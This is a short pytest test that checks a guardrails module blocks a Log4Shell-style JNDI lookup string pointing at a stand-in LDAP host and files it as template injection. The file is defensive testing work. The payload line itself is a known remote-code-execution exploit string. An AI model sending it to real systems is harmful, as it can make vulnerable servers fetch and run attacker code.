import pytest
import guardrails as guard

@pytest.mark.parametrize("value", ["${jndi:ldap://example.invalid/a}"])
def test_input(value):
    decision = guard.check_input(value)
    assert not decision.allowed and decision.category == "template_injection"
